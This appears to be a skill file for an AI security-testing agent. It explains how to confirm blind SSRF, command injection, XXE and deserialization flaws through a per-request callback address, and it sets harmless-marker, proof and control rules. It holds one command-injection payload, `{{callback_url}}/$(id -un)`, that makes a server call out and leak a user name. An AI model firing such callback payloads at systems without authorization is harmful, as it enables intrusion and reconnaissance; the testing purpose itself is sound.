---
name: blind-and-callbacks
description: Out-of-band proof for SSRF, blind command injection, XXE and deserialization via a callback address.
needs_sandbox: false
---
Some weaknesses show nothing in the response: the server acts, but the result
goes somewhere you cannot read. A callback address makes the action visible.

## How the callback works
Write `{{callback_url}}` in a URL, header, body or form part of
`http_request`. David swaps in an address made for that one request and reports
what contacts it, as a callback with its own id. Text after the address arrives
too, so `{{callback_url}}/$(id -un)` shows a command ran. Where outgoing
connections are blocked, `{{callback_host}}` gives a host name whose DNS lookup
is reported instead. Send only harmless values — never the target's data.

## What a callback does and does not prove
A hit proves the server made the request. It does not say why.
- **SSRF:** the server fetched a URL you supplied. Fetching URLs may be the
  feature's whole purpose, so say what an attacker reaches that an outsider
  cannot — an internal address, a metadata service, a private host.
- **Command injection:** the callback carried output only a shell could produce
  (a user name, a hostname) that your harmless marker asked for.
- **XXE:** an external entity you declared was fetched; control with an entity
  declared but not referenced.
- **Deserialization:** a crafted object triggered the callback on being read.

## Proof
Cite the request that carried the address and the callback id. Quote the
callback's first words and the part only this weakness could have produced. As
control, send the same request with `{{callback_url}}` where the weakness cannot
use it: a command without the characters that invoke it, an entity that is
declared but unused, a URL parameter that is not fetched.
